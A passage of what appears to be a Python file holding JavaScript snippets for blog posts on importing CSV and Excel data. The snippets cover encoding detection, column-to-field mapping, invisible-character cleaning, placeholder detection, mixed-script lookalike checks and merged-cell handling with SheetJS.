  const result = (encoding, text, sure, reason, options = []) => ({ encoding, text, sure, reason, options });
  const refuse = (reason) => result(null, null, false, reason);

  const startsWith = (...signature) => signature.every((b, i) => bytes[i] === b);
  if (startsWith(0x50, 0x4b, 0x03, 0x04)) return refuse("this is a ZIP file, probably an .xlsx renamed to .csv");
  if (startsWith(0xd0, 0xcf, 0x11, 0xe0)) return refuse("this is an old .xls file renamed to .csv");
  const bom = sniffBom(bytes);
  if (bom && !bom.encoding) return refuse("UTF-32 file: save it as UTF-8 and try again");
  const unicode = bom ? bom.encoding : guessUtf16(bytes);
  if (unicode) {
    const text = decodeStrict(bytes, unicode); // also removes the BOM
    if (text === null) return refuse(`looks like ${unicode} but is not valid ${unicode}`);
    return result(unicode, text, true, bom ? "byte order mark" : "UTF-16 zero-byte pattern");
  }
  if (bytes.includes(0)) return refuse("contains zero bytes: a binary file, or UTF-16 without a byte order mark");

  const utf8 = decodeStrict(bytes, "utf-8");
  if (utf8 !== null) return result("utf-8", utf8, true, "valid UTF-8");

  const options = legacy
    .map((encoding) => ({ encoding, text: decodeStrict(bytes, encoding) }))
    .filter((option) => option.text !== null)
    .map((option) => ({ ...option, score: plausibility(option.text) }))
    .sort((a, b) => b.score - a.score);
  const scores = options.map(({ encoding, score }) => ({ encoding, score })); // for an encoding picker
  const flagUtf8 = (reason) => result("utf-8", new TextDecoder().decode(bytes), false, reason, scores);

  const cut = cutCharacterAtEnd(bytes);
  const before = cut > 0 ? bytes.subarray(0, cut) : null;
  if (before && before.some((b) => b >= 0x80) && decodeStrict(before, "utf-8") !== null)
    return flagUtf8(`UTF-8 cut off in the middle of a character at the end (line ${lineAt(bytes, cut)})`);
  const damage = utf8Damage(bytes);
  if (damage.share >= 0.9) return flagUtf8(`UTF-8 with invalid bytes, first on line ${lineAt(bytes, damage.firstInvalid)}`);

  if (options.length === 0) return refuse(`not valid UTF-8 or ${legacy.join(", ")}`);
  const [best, next] = options;
  if (best.score < 0.9)
    return result(best.encoding, best.text, false, `no encoding gives clean text (best guess: ${best.encoding})`, scores);
  if (next && best.score - next.score < 0.3)
    return result(best.encoding, best.text, false, `${best.encoding} and ${next.encoding} both give clean text`, scores);
  return result(best.encoding, best.text, true, `not UTF-8, clean as ${best.encoding}`, scores);
}'''
DEC_USE = r'''async function readCsvText(file, legacy) {
  const bytes = new Uint8Array(await file.arrayBuffer());
  const decoded = decodeCsv(bytes, legacy);
  // When decoded.sure is false, show a preview and let the user pick another encoding.
  // decodeAs returns null if the bytes are not valid in the chosen encoding; switching
  // back to the first result always works, even for damaged UTF-8.
  const decodeAs = (encoding) => (encoding === decoded.encoding ? decoded.text : decodeStrict(bytes, encoding));
  return { ...decoded, decodeAs };
}

const { encoding, text, sure, reason, options, decodeAs } = await readCsvText(file, ["windows-1252", "shift_jis"]);'''



# --- blog/map-spreadsheet-columns-to-fields-javascript ---
MAP_PROBLEM = r'''const EMAIL_NAMES = ["email", "e-mail", "email address", "mail"];
const exactMatch = (header) => EMAIL_NAMES.includes(header.trim().toLowerCase());
exactMatch("E-mail");             // true
exactMatch("E-Mail-Adresse");     // false
exactMatch("Email\u00A0address");  // false
exactMatch("Ｅｍａｉｌ");         // false

const looseMatch = (header) => header.toLowerCase().includes("mail");
looseMatch("Mailing address");    // true
looseMatch("Email opt-in");       // true'''
MAP_NORMALIZE = r'''function normalizeHeader(text) {
  return String(text ?? "")
    // Ｅｍａｉｌ -> Email, ﾒｰﾙ -> メール, no-break space -> space
    .normalize("NFKC")
    // zero-width spaces and byte order marks
    .replace(/\p{Cf}/gu, "")
    // signupDate -> signup Date
    .replace(/(\p{Ll})(\p{Lu})/gu, "$1 $2")
    .toLowerCase()
    // é -> e, but the mark in Japanese ド stays
    .normalize("NFD")
    .replace(/(\p{Script=Latin})\p{M}+/gu, "$1")
    .normalize("NFC")
    // punctuation, underscores and runs of spaces -> one space
    .replace(/[^\p{L}\p{N}]+/gu, " ")
    .trim();
}

// Plurals count as the same word. "address" is left alone.
function stem(word) {
  if (/(ss|x|ch|sh)es$/.test(word)) return word.slice(0, -2); // addresses
  if (word.length > 3 && /[^s]s$/.test(word)) return word.slice(0, -1); // plans
  return word;
}
const words = (text) => normalizeHeader(text).split(" ").filter(Boolean).map(stem);
const headerKey = (text) => words(text).join(" ");'''
MAP_COMPARE = r'''// True when b is a with one letter changed, added or removed,
// or with two neighbouring letters swapped.
function oneEditApart(a, b) {
  if (a === b || Math.abs(a.length - b.length) > 1) return false;
  let i = 0;
  while (a[i] === b[i]) i++; // length of the common start
  if (a.length === b.length) {
    return a.slice(i + 1) === b.slice(i + 1) ||
      (a[i] === b[i + 1] && a[i + 1] === b[i] && a.slice(i + 2) === b.slice(i + 2));
  }
  const [longer, shorter] = a.length > b.length ? [a, b] : [b, a];
  return longer.slice(i + 1) === shorter.slice(i);
}

function compareNames(header, name) {
  const h = words(header), n = words(name);
  if (!h.length || !n.length) return null;
  const hJoined = h.join(""), nJoined = n.join("");
  if (hJoined === nJoined) return { score: 1, why: `same as "${name}"` };
  const contained = n.every((w) => h.includes(w));
  if (contained && h.length === n.length) {
    return { score: 0.95, why: `same words as "${name}"` };
  }
  if (contained) {
    return { score: 0.5 + 0.4 * (n.length / h.length), why: `contains "${name}"` };
  }
  const longEnough = Math.min(hJoined.length, nJoined.length) >= 5;
  if (longEnough && oneEditApart(hJoined, nJoined)) {
    return { score: 0.6, why: `spelled like "${name}"` };
  }
  return null;
}'''
MAP_FIELDS = r'''const looksLikeEmail = (v) => /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(String(v).trim());
const looksLikeNumber = (v) =>
  typeof v === "number" || /^[-+(]?[$€£¥]?\s?\d[\d.,\s']*\)?$/.test(String(v).trim());

const FIELDS = [
  { key: "name", label: "Full name", required: true,
    aliases: ["name", "customer name", "contact name", "氏名", "名前"] },
  { key: "email", label: "Email", required: true,
    looksLike: looksLikeEmail, findByValues: true,
    aliases: ["email address", "mail", "e-mail address", "email adresse",
              "メールアドレス", "メール"] },
  { key: "company", label: "Company",
    aliases: ["company name", "organization", "organisation", "会社名"] },
  { key: "phone", label: "Phone",
    aliases: ["phone number", "telephone", "tel", "mobile", "電話番号"] },
  { key: "mrr", label: "MRR", looksLike: looksLikeNumber,
    aliases: ["monthly revenue", "monthly recurring revenue"] },
];'''
MAP_COLUMNS = r'''const MIN_SCORE = 0.6;   // weaker name matches are ignored
const SURE_SCORE = 0.95; // weaker name matches need values to confirm them
const CLOSE = 0.1;       // a rival this close makes the choice a guess

// 0 -> "A", 27 -> "AB"
function columnLetter(i) {
  const prefix = i >= 26 ? columnLetter(Math.floor(i / 26) - 1) : "";
  return prefix + String.fromCharCode(65 + (i % 26));
}

// How many sample values pass the field's check (null: nothing to check).
function valueShare(field, values = []) {
  const filled = values.filter((v) => v != null && String(v).trim() !== "");
  if (!field.looksLike || !filled.length) return null;
  const pass = filled.filter(field.looksLike).length;
  const text = `${pass} of ${filled.length} values look like ${field.label}`;
  return { pass, of: filled.length, text };
}

function bestNameMatch(header, field, remembered) {
  const key = headerKey(header);
  if (key && remembered[key] === field.key) {
    return { score: 1, why: "chosen by a user before" };
  }
  let best = null;
  for (const name of [field.key, field.label, ...(field.aliases ?? [])]) {
    const m = compareNames(header, name);
    if (m && (!best || m.score > best.score)) best = m;
  }
  return best;
}

function mapColumns(headers, fields, { samples = [], remembered = {} } = {}) {
  // Columns that matched a field but were not used: column -> { key, why, second }.
  // second: a better column already fills that field.
  const notUsed = new Map();
  const note = (column, key, why, second = false) => {
    if (!notUsed.has(column)) notUsed.set(column, { key, why, second });
  };

  // 1. Pairs whose names match and whose values do not contradict them.
  const pairs = [];
  fields.forEach((field, f) => headers.forEach((header, column) => {
    const best = bestNameMatch(header, field, remembered);
    if (!best || best.score < MIN_SCORE) return;
    const share = valueShare(field, samples[column]);
    if (share && share.pass / share.of < 0.5) {
      return note(column, field.key, `matched by name, but only ${share.text}`);
    }
    const confirmed = share && share.pass / share.of >= 0.9;
    const doubt = share && !confirmed && `only ${share.text}`;
    pairs.push({ f, column, ...best, confirmed, doubt });
  }));

  // 2. Best pairs first; each field and each column is used once.
  pairs.sort((a, b) => b.score - a.score || a.column - b.column || a.f - b.f);
  const byField = Object.fromEntries(fields.map((field) => [field.key, null]));
  const usedBy = new Map(); // column -> field key
  for (const p of pairs) {
    const field = fields[p.f], taken = byField[field.key];
    if (usedBy.has(p.column)) continue;
    if (taken) {
      const where = columnLetter(taken.column);
      const why = `also matches ${field.label}, which column ${where} already fills`;
      note(p.column, field.key, why, true);
      continue;
    }
    // A rival scores almost as well and could still be used: another free column
    // for this field, or another empty field for this column.
    const rival = pairs.find((q) => q !== p && q.score >= p.score - CLOSE && (
      (q.f === p.f && !usedBy.has(q.column)) ||
      (q.column === p.column && !byField[fields[q.f].key])));
    const doubts = [];
    if (p.score < SURE_SCORE && !p.confirmed) doubts.push("weak name match");
    const rivalColumn = rival && columnLetter(rival.column);
    if (rival?.f === p.f) doubts.push(`column ${rivalColumn} matches too`);
    else if (rival) doubts.push(`could also be ${fields[rival.f].label}`);
    if (p.doubt) doubts.push(p.doubt);
    const header = headers[p.column], sure = !doubts.length;
    byField[field.key] = { column: p.column, header, why: p.why, sure, doubts };
    usedBy.set(p.column, field.key);
  }

  // 3. Fields still empty: the one unused column whose values look right (9 in 10).
  for (const field of fields) {
    if (byField[field.key] || !field.findByValues) continue;
    const fits = headers.map((_, column) => column).filter((column) => {
      const share = !usedBy.has(column) && valueShare(field, samples[column]);
      return share && share.pass / share.of >= 0.9;
    });
    if (fits.length !== 1) {
      const why = `values look like ${field.label}, but so do other columns`;
      fits.forEach((column) => note(column, field.key, why));
      continue;
    }
    const [column] = fits, header = headers[column];
    const why = `values look like ${field.label}`;
    const doubts = ["matched by its values, not its name"];
    byField[field.key] = { column, header, why, sure: false, doubts };
    usedBy.set(column, field.key);
  }

  const unmatched = headers
    .map((header, column) => ({ column, header }))
    .filter(({ column }) => !usedBy.has(column))
    .map((c) => ({ ...c, why: notUsed.get(c.column)?.why ??
      (normalizeHeader(c.header) ? "no field has this name" : "empty header") }));
  const missing = fields.filter((f) => f.required && !byField[f.key])
    .map((f) => f.key);
  // A person should look when a field stayed empty although a column's name
  // matched it, or when a second column matches a filled field (Email, Email 2).
  const needsLook = unmatched.some(({ column }) => {
    const n = notUsed.get(column);
    return n && (n.second || !byField[n.key]);
  });
  const allSure = Object.values(byField).every((m) => !m || m.sure);
  const sure = !missing.length && !needsLook && allSure;
  return { byField, unmatched, missing, sure };
}'''
MAP_REMEMBER = r'''// After the user confirms the mapping screen, store their choices
// (in your database or in localStorage).
function rememberMapping(remembered, headers, byField) {
  for (const [key, match] of Object.entries(byField)) {
    const header = match && headerKey(headers[match.column]);
    if (header) remembered[header] = key; // blank headers are not remembered
  }
  return remembered;
}'''
MAP_USE = r'''// rows: arrays of cells from your CSV or Excel parser.
// headerRow: the index of the header row.
function suggestMapping(rows, headerRow, remembered = {}) {
  const headers = rows[headerRow] ?? [];
  // 50 data rows are enough to check the values.
  const firstRows = rows.slice(headerRow + 1, headerRow + 51);
  const samples = headers.map((_, column) => firstRows.map((row) => row?.[column]));
  return mapColumns(headers, FIELDS, { samples, remembered });
}

// Rows whose mapped cells are all blank are skipped.
function applyMapping(rows, headerRow, byField) {
  const used = Object.entries(byField).filter(([, match]) => match);
  const cell = (row, match) => row?.[match.column] ?? "";
  const toRecord = (row) =>
    Object.fromEntries(used.map(([key, match]) => [key, cell(row, match)]));
  return rows.slice(headerRow + 1)
    .filter((row) => used.some(([, match]) => String(cell(row, match)).trim() !== ""))
    .map(toRecord);
}'''



# --- blog/find-invisible-characters-csv-excel-javascript ---
INV_PROBLEM = r'''const typed = "ana@example.com";
const imported = "ana@example.com\u200B"; // a zero width space at the end

typed === imported;                // false
imported.length;                   // 16
imported.trim() === typed;         // false: trim() keeps U+200B
"\u00A0ana@example.com".trim() === typed; // true: trim() removes U+00A0'''
INV_FIND = r'''// Control (Cc), format (Cf) and separator (Z) characters, plus three blank
// characters that Unicode files as letters or symbols. The plain space is a
// separator too, so the code below always lets " " through.
const HIDDEN = /^[\p{Cc}\p{Cf}\p{Z}\u2800\u3164\uFFA0]$/u;

const NAMES = {
  "\t": "tab",
  "\n": "line feed",
  "\r": "carriage return",
  "\u00A0": "no-break space",
  "\u00AD": "soft hyphen",
  "\u200B": "zero width space",
  "\u200C": "zero width non-joiner",
  "\u200D": "zero width joiner",
  "\u200E": "left-to-right mark",
  "\u200F": "right-to-left mark",
  "\u2028": "line separator",
  "\u202F": "narrow no-break space",
  "\u2060": "word joiner",
  "\u2800": "braille pattern blank",
  "\u3000": "ideographic space",
  "\u3164": "hangul filler",
  "\uFEFF": "byte order mark",
  "\uFFA0": "halfwidth hangul filler",
};

const codeOf = (ch) =>
  "U+" + ch.codePointAt(0).toString(16).toUpperCase().padStart(4, "0");
const nameOf = (ch) => NAMES[ch] ?? (/\p{Zs}/u.test(ch) ? "space" : "invisible character");
const isHidden = (ch) => ch !== " " && HIDDEN.test(ch);

// For logs and previews: "ana@example.com<U+200B>"
const showHidden = (text) =>
  [...String(text ?? "")].map((ch) => (isHidden(ch) ? `<${codeOf(ch)}>` : ch)).join("");'''
INV_CLEAN = r'''// Invisible on purpose: the non-joiner and joiner (U+200C, U+200D), the
// left-to-right and right-to-left marks (U+200E, U+200F), and the tag
// characters that some flag emoji are built from. Keep them in text.
const KEEP_IN_TEXT = /^[\u200C-\u200F\u{E0020}-\u{E007F}]$/u;

function cleanCell(value, kind) {
  if (kind !== "id" && kind !== "text") {
    throw new TypeError(`kind must be "id" or "text", got ${kind}`);
  }
  const chars = [...String(value ?? "")]; // one entry per code point
  const changes = [];
  let out = "";
  for (let position = 0; position < chars.length; position++) {
    const ch = chars[position];
    if (!isHidden(ch)) {
      out += ch;
      continue;
    }
    if (ch === "\r" && chars[position + 1] === "\n") continue; // Windows line end
    let to = ""; // drop it, unless a rule below says otherwise
    if (/[\n\r\v\f\u0085\u2028\u2029]/.test(ch)) to = "\n";
    else if (ch === "\t" || /\p{Zs}/u.test(ch)) to = " ";
    else if (kind === "text" && KEEP_IN_TEXT.test(ch)) to = ch;
    if (to !== ch) changes.push({ position, code: codeOf(ch), name: nameOf(ch), to });
    out += to;
  }
  out = out.trim();
  let error = null;
  if (kind === "id") {
    if (/\s/.test(out)) error = "contains a space or line break";
    if (!out && changes.length) error = "contains only invisible characters";
    // NFKC turns full-width letters and digits into ASCII: "ＡＢ１２" -> "AB12".
    const normalized = out.normalize("NFKC").trim();
    if (normalized !== out) {
      changes.push({ position: null, code: "NFKC", name: "NFKC normalization", to: normalized });
      out = normalized;
      if (!error && /\s/.test(out)) error = "contains a character that NFKC turns into a space";
    }
  }
  return { value: out, changes, error };
}'''
INV_USE = r'''const COLUMN_KINDS = { email: "id", sku: "id", name: "text", note: "text" };

function describe(change) {
  if (change.code === "NFKC") return `normalized to "${change.to}" (NFKC)`;
  // Positions are counted from 1 for people; cleanCell counts from 0.
  const what = `${change.name} (${change.code}) at position ${change.position + 1}`;
  if (change.to === "") return `removed ${what}`;
  return `${what} became ${change.to === " " ? "a space" : "a line break"}`;
}

// rows: objects keyed by column. firstRowNumber: the file row of rows[0]
// (2 when row 1 holds the headers), so messages match what the user sees.
function cleanRows(rows, firstRowNumber = 2) {
  const clean = [], notes = [], errors = [];
  const firstRowOfEmail = new Map();
  rows.forEach((row, i) => {
    const rowNumber = firstRowNumber + i;
    const out = { ...row }; // columns not in COLUMN_KINDS are kept as they are
    for (const [column, kind] of Object.entries(COLUMN_KINDS)) {
      const { value, changes, error } = cleanCell(row[column], kind);
      out[column] = value;
      for (const c of changes) notes.push(`Row ${rowNumber}, ${column}: ${describe(c)}`);
      if (error) errors.push(`Row ${rowNumber}, ${column}: ${error}`);
    }
    // Compare emails only after cleaning; add .toLowerCase() if your app ignores case.
    const seen = firstRowOfEmail.get(out.email);
    if (out.email && seen) errors.push(`Row ${rowNumber}, email: same as row ${seen}`);
    else if (out.email) firstRowOfEmail.set(out.email, rowNumber);
    clean.push(out);
  });
  return { clean, notes, errors };
}'''
INV_EXAMPLE = r'''const { clean, notes, errors } = cleanRows([
  { email: "ana@example.com", sku: "ＡＢ－１２３", name: "Ana Lima", note: "" },
  { email: "ana@example.com\u200B", sku: "AB-124", name: "Ana\u00A0Lima", note: "Call\r\nafter 5" },
  { email: "ken@example.com", sku: "AB 125", name: "Ken", note: "" },
]);
clean[0].sku; // "AB-123"
clean[1].note; // "Call\nafter 5"
notes;
// ["Row 2, sku: normalized to \"AB-123\" (NFKC)",
//  "Row 3, email: removed zero width space (U+200B) at position 16",
//  "Row 3, name: no-break space (U+00A0) at position 4 became a space"]
errors;
// ["Row 3, email: same as row 2",
//  "Row 4, sku: contains a space or line break"]'''

# --- blog/find-placeholder-values-csv-excel-javascript ---
PH_PROBLEM = r'''const row = { email: "N/A", name: "   ", company: "-" };
Boolean(row.email);       // true
row.name.length > 0;      // true
row.company !== "";       // true
'''

PH_STATUS = r'''// Text that stands for "no value", compared in lower case, with spaces,
// opening and closing brackets and trailing dots or question marks removed,
// so "(None)", "[blank]", "N/A." and "TBD?" match.
const PLACEHOLDERS = new Set([
  "n/a", "n.a", "na", "none", "null", "nil", "nan", "undefined", "unknown",
  "notapplicable", "notavailable", "notprovided", "tbd", "tba", "tbc", "blank", "empty", "missing",
]);

// A cell made only of punctuation: "-", "- -", "?", "...", "/", "#", "—".
const ONLY_PUNCTUATION = /^\p{P}+$/u;

// Formula errors, as a CSV export writes them: "#N/A", "#REF!", "#DIV/0!".
// The second part catches any "#WORD!" or "#WORD?" so newer error names are found too.
// Case-insensitive, so a hand-typed "#n/a" is caught.
const FORMULA_ERROR = /^#(N\/A|GETTING_DATA|[A-Z][A-Z0-9\/_]*[!?])$/i;

// Returns "value", "blank", "placeholder" or "formula error".
// allowed: values that look like placeholders but are real in this column,
// compared exactly after trim(), for example ["NA"] in a country column.
function cellStatus(value, allowed = []) {
  if (value === null || value === undefined) return "blank";
  const text = String(value).trim();
  if (text === "") return "blank";
  if (allowed.includes(text)) return "value";
  if (FORMULA_ERROR.test(text)) return "formula error";
  const squeezed = text.toLowerCase().replace(/\s+/g, "");
  if (ONLY_PUNCTUATION.test(squeezed)) return "placeholder";
  const key = squeezed.replace(/^[(\[<]+|[)\]>.?]+$/g, "");
  if (PLACEHOLDERS.has(key)) return "placeholder";
  return "value";
}
'''

PH_CHECK = r'''// columns: { field: { required, allowed } }. records: objects from your parser,
// each with the spreadsheet row number in rowNumber.
// Import rows only when no problem has level "error".
function checkRecords(records, columns) {
  const rows = [];
  const problems = [];
  const skipped = [];
  for (const record of records) {
    const statuses = Object.keys(columns).map((field) =>
      [field, cellStatus(record[field], columns[field].allowed)]);
    // A row with nothing in it is padding, not a record with missing values.
    if (statuses.every(([, status]) => status === "blank")) { skipped.push(record.rowNumber); continue; }

    const out = { rowNumber: record.rowNumber };
    for (const [field, status] of statuses) {
      const value = record[field];
      if (status === "value") { out[field] = value; continue; }
      out[field] = null;
      const problem = { row: record.rowNumber, field, value: value ?? "", status };
      if (status === "formula error" || columns[field].required) problems.push({ ...problem, level: "error" });
      else if (status === "placeholder") problems.push({ ...problem, level: "note" });
    }
    rows.push(out);
  }
  if (rows.length === 0) problems.push({ row: null, field: null, value: "", status: "no data rows", level: "error" });
  return { rows, problems, skipped };
}

function describe(problem) {
  if (problem.status === "no data rows") return "The file has no data rows.";
  const where = `Row ${problem.row}, ${problem.field}: `;
  const shown = JSON.stringify(String(problem.value));
  if (problem.status === "formula error") return where + `${shown} is a formula error in the file. Fix it there and export again.`;
  if (problem.level === "note") return where + `${shown} was read as empty.`;
  if (problem.status === "blank") return where + "is empty, but this column is required.";
  return where + `${shown} is a placeholder, but this column is required.`;
}
'''

PH_EXAMPLE = r'''const columns = {
  email:   { required: true },
  country: { required: true, allowed: ["NA"] }, // "NA" is Namibia
  phone:   {},
};
const { rows, problems, skipped } = checkRecords([
  { rowNumber: 2, email: "ana@example.com", country: "NA",  phone: "n/a" },
  { rowNumber: 3, email: "N/A",             country: "DE",  phone: "" },
  { rowNumber: 4, email: "bo@example.com",  country: "  ",  phone: "#REF!" },
  { rowNumber: 5, email: "",                country: "",    phone: "" },
], columns);

problems.map(describe);
// [ 'Row 2, phone: "n/a" was read as empty.',
//   'Row 3, email: "N/A" is a placeholder, but this column is required.',
//   'Row 4, country: is empty, but this column is required.',
//   'Row 4, phone: "#REF!" is a formula error in the file. Fix it there and export again.' ]
skipped;       // [5]  (row numbers of empty rows)
rows[0].phone; // null
'''

PH_SHEETJS = r'''// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz
import * as XLSX from "xlsx";

// Records from the first sheet, with Excel error cells kept as their text ("#REF!")
// and the spreadsheet row number in rowNumber. headers: { "Header text": "field" }.
function readRecords(bytes, headers) {
  // raw: true keeps CSV text as text, so "0123" is not turned into the number 123.
  const workbook = XLSX.read(bytes, { raw: true });
  const sheet = workbook.Sheets[workbook.SheetNames[0]];
  if (!sheet || !sheet["!ref"]) return [];
  const range = XLSX.utils.decode_range(sheet["!ref"]);
  const cellText = (r, c) => {
    const cell = sheet[XLSX.utils.encode_cell({ r, c })];
    if (!cell) return "";
    if (cell.t === "e") return cell.w ?? "#ERROR!"; // w holds the error text, such as "#REF!"
    return cell.v;
  };
  // The first row holds the headers.
  const fieldOf = [];
  for (let c = range.s.c; c <= range.e.c; c++) {
    const header = String(cellText(range.s.r, c)).trim();
    if (Object.hasOwn(headers, header)) fieldOf[c] = headers[header]; // not "constructor" etc.
  }
  const records = [];
  for (let r = range.s.r + 1; r <= range.e.r; r++) {
    const record = { rowNumber: r + 1 };
    for (let c = range.s.c; c <= range.e.c; c++) if (fieldOf[c]) record[fieldOf[c]] = cellText(r, c);
    records.push(record);
  }
  return records;
}
'''

LK_PROBLEM = r'''const typed = "paypal";
const imported = "p\u0430yp\u0430l"; // both a's are CYRILLIC SMALL LETTER A (U+0430)

imported === typed;                   // false
imported.toLowerCase() === typed;     // false
imported.normalize("NFKC") === typed; // false: NFKC does not touch it
/^[\x20-\x7E]+$/.test(imported);      // false: an ASCII-only rule does catch it
'''

LK_SCRIPTS = r'''// Scripts to tell apart. A letter in a script that is not listed counts as "Other".
const SCRIPTS = ["Latin", "Greek", "Cyrillic", "Armenian", "Georgian", "Cherokee", "Hebrew",
  "Arabic", "Devanagari", "Thai", "Han", "Hiragana", "Katakana", "Hangul", "Bopomofo"];
const SCRIPT_TESTS = SCRIPTS.map((name) =>
  [name, new RegExp(`\\p{Script_Extensions=${name}}`, "u")]);

// Writing systems that mix scripts on purpose (UTS #39 calls them Hanb, Jpan and Kore).
const WRITING_SYSTEMS = {
  Han: ["Han with Bopomofo", "Japanese", "Korean"],
  Hiragana: ["Japanese"],
  Katakana: ["Japanese"],
  Hangul: ["Korean"],
  Bopomofo: ["Han with Bopomofo"],
};

// Most digits, punctuation, spaces, emoji and combining marks belong to every script.
const ANY_SCRIPT = /[\p{Script_Extensions=Common}\p{Script_Extensions=Inherited}]/u;

// The scripts one character can belong to, or null for "any script".
// Cached, because a regular expression per script is slow on large files.
const scriptCache = new Map();
function scriptsOf(char) {
  if (!scriptCache.has(char)) scriptCache.set(char, findScripts(char));
  return scriptCache.get(char);
}
function findScripts(char) {
  if (ANY_SCRIPT.test(char)) return null;
  const found = SCRIPT_TESTS.filter(([, test]) => test.test(char)).map(([name]) => name);
  if (found.length === 0) return ["Other"];
  return [...found, ...new Set(found.flatMap((name) => WRITING_SYSTEMS[name] ?? []))];
}

// The scripts that every character in text can belong to.
// null: no letters at all. []: the text mixes scripts.
function resolvedScripts(text) {
  let common = null;
  for (const char of text) {
    const scripts = scriptsOf(char);
    if (scripts === null) continue;
    common = common === null ? scripts : common.filter((name) => scripts.includes(name));
  }
  return common;
}
'''

LK_CHECK = r'''const codeOf = (char) =>
  "U+" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, "0");
const SYSTEM_NAMES = new Set(Object.values(WRITING_SYSTEMS).flat());
// "U+0430 Cyrillic", for messages: scripts only, not the writing systems.
function label(char) {
  if (/\p{M}/u.test(char)) return `${codeOf(char)} combining mark`;
  const scripts = scriptsOf(char)?.filter((name) => !SYSTEM_NAMES.has(name)) ?? ["Common"];
  return `${codeOf(char)} ${scripts.join("/")}`;
}
// Puts square brackets around the characters isOdd picks out.
function describe(chars, isOdd) {
  const marked = chars.map((char) => (isOdd(char) ? `[${char}]` : char)).join("");
  return { marked, odd: [...new Set(chars.filter(isOdd).map(label))] };
}

// UTS #39 "Highly Restrictive" also allows Latin with Japanese, Korean or Chinese.
const WITH_LATIN = ["Japanese", "Korean", "Han with Bopomofo"];
function isMixed(text) {
  const scripts = resolvedScripts(text);
  if (scripts === null || scripts.length > 0) return false;
  const rest = [...text].filter((char) => !scriptsOf(char)?.includes("Latin")).join("");
  return !resolvedScripts(rest)?.some((name) => WITH_LATIN.includes(name));
}

// Names and other text: null, or the characters that are not in the main script.
// preferred: the script your users write. It is the main one whenever the text uses it.
function checkText(text, preferred = "Latin") {
  const chars = [...String(text ?? "")];
  if (!isMixed(chars.join(""))) return null;
  const counts = new Map();
  for (const char of chars) {
    for (const name of scriptsOf(char) ?? []) counts.set(name, (counts.get(name) ?? 0) + 1);
  }
  const top = Math.max(...counts.values());
  const main = counts.has(preferred) ? preferred : [...counts].find(([, n]) => n === top)[0];
  // Next to Latin, the Japanese, Korean or Chinese part most characters share is allowed.
  const partner = main === "Latin"
    ? WITH_LATIN.filter((name) => counts.has(name)).sort((a, b) => counts.get(b) - counts.get(a))[0]
    : undefined;
  const isOdd = (char) => {
    const scripts = scriptsOf(char);
    return scripts !== null && !scripts.includes(main) && !scripts.includes(partner);
  };
  return { main, ...describe(chars, isOdd) };
}

// IDs such as emails, SKUs and customer numbers: null, or the characters that are not ASCII.
function checkId(value) {
  const chars = [...String(value ?? "")];
  const isOdd = (char) => char.codePointAt(0) > 0x7f;
  return chars.some(isOdd) ? describe(chars, isOdd) : null;
}
'''

LK_USE = r'''const COLUMN_KINDS = { email: "id", sku: "id", name: "text", company: "text" };

// records: objects from your parser, after cleaning invisible characters. Each has
// rowNumber, the row in the file, so messages still point to the right row
// when the parser skips blank rows or the header is not on row 1.
function checkRecords(records, preferred = "Latin") {
  const warnings = [];
  for (const record of records) {
    for (const [column, kind] of Object.entries(COLUMN_KINDS)) {
      const found = kind === "id" ? checkId(record[column]) : checkText(record[column], preferred);
      if (!found) continue;
      const problem = kind === "id" ? "is not plain ASCII:" : `mixes ${found.main} with`;
      const where = `Row ${record.rowNumber}, ${column}`;
      warnings.push(`${where}: "${found.marked}" ${problem} ${found.odd.join(", ")}.`);
    }
  }
  return warnings;
}
'''

LK_EXAMPLE = r'''checkRecords([
  { rowNumber: 2, email: "ana@example.com", sku: "AB-123",
    name: "Ana Petrova", company: "Acme" },
  { rowNumber: 3, email: "bo@ex\u0430mple.com", sku: "AB-124",
    name: "Bo Chen", company: "\u0410cme" },
  { rowNumber: 5, email: "chloe@example.com", sku: "\u039a\u039c-7",
    name: "Chlo\u00eb \u041c. Martin", company: "Zeta" },
]);
// [ 'Row 3, email: "bo@ex[а]mple.com" is not plain ASCII: U+0430 Cyrillic.',
//   'Row 3, company: "[А]cme" mixes Latin with U+0410 Cyrillic.',
//   'Row 5, sku: "[Κ][Μ]-7" is not plain ASCII: U+039A Greek, U+039C Greek.',
//   'Row 5, name: "Chloë [М]. Martin" mixes Latin with U+041C Cyrillic.' ]
'''


# --- blog/fill-merged-cells-excel-import-sheetjs ---
MD_PROBLEM = r'''// Orders.xlsx: "North" is merged over A2:A4, "Note: amounts in EUR" over A6:D6.
const sheet = workbook.Sheets[workbook.SheetNames[0]];
const records = XLSX.utils.sheet_to_json(sheet, { defval: "" });
records.length;          // 5
records[1].Region;       // ''  (Bo's row: "North" is stored in A2 only)
records[4].Region;       // 'Note: amounts in EUR'  (the footnote, read as an order)
sheet["!merges"].length; // 2
'''

MD_READ = r'''// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz
import * as XLSX from "xlsx";

const isEmpty = (value) => String(value ?? "").trim() === "";
const isLabel = (value) => typeof value === "string" && value.trim() !== "";

// Reads the first sheet of an .xlsx file.
// rows: one array of cells per row. merges: the merged ranges.
// Both count from 0 at the first cell of the sheet's stored range (origin).
function readXlsx(bytes) {
  const data = bytes instanceof ArrayBuffer ? new Uint8Array(bytes) : bytes;
  // An .xlsx file is a zip archive, and zip archives start with the bytes "PK".
  if (data[0] !== 0x50 || data[1] !== 0x4b) throw new TypeError("not an .xlsx file");
  const workbook = XLSX.read(data);
  const sheet = workbook.Sheets[workbook.SheetNames[0]];
  if (!sheet?.["!ref"]) return { rows: [], merges: [], origin: { r: 0, c: 0 } };
  const origin = XLSX.utils.decode_range(sheet["!ref"]).s;
  const rows = XLSX.utils.sheet_to_json(sheet, {
    header: 1, defval: "", blankrows: true, raw: true });
  const merges = (sheet["!merges"] ?? []).map((m) => ({
    address: XLSX.utils.encode_range(m), // "A2:A4", for messages
    top: m.s.r - origin.r, bottom: m.e.r - origin.r,
    left: m.s.c - origin.c, right: m.e.c - origin.c,
  }));
  return { rows, merges, origin };
}
'''

MD_FILL = r'''// Fills the merges in the data that are safe to fill; reports the others.
// Changes rows in place. firstData: index of the first row under the header.
// width: number of columns in the table.
function fillMerges(rows, merges, firstData, width, origin) {
  const notes = [];
  const problems = [];
  const skipRows = new Set();
  const excelAddress = (r, c) => XLSX.utils.encode_cell({ r: origin.r + r, c: origin.c + c });
  // Only the table's columns count: a stray comment further right does not make a row data.
  const blank = (row) => row.slice(0, width).every(isEmpty);
